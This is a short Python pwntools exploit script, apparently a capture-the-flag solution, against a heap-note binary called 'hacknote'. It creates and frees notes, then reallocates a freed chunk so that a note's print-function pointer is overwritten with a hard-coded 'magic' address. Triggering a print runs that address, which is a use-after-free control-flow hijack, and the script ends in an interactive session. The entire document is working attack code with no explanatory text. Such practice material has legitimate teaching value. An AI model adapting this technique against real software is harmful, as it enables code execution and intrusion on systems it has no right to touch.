#!/usr/bin/env python3

from pwn import *

exe = ELF("./hacknote")

context.binary = exe


def conn():
    if args.LOCAL:
        io = process('./hacknote')
        if args.GDB:
            gdb.attach(io)
    else:
        io = remote("addr", 1337)

    return io


io = conn()


def add(size,content):
    io.recvuntil("Your choice :")
    io.sendline("1")
    io.recvuntil("size :")
    io.sendline(str(size))
    io.recvuntil("Content :")
    io.sendline(content)

def delete(index):
    io.recvuntil("Your choice :")
    io.sendline("2")
    io.recvuntil("Index :")
    io.sendline(str(index))

def print_(index):
    io.recvuntil("Your choice :")
    io.sendline("3")
    io.recvuntil("Index :")
    io.sendline(str(index))
magic=0x08048945
add(30,"HAPPY")
add(30,"HAPPY")
add(30,"HAPPY")
delete(1)
delete(2)
add(8,p32(magic))
#gdb.attach(io)
#pause()
print_(1)
#gdb.attach(io)
#pause()
io.interactive()
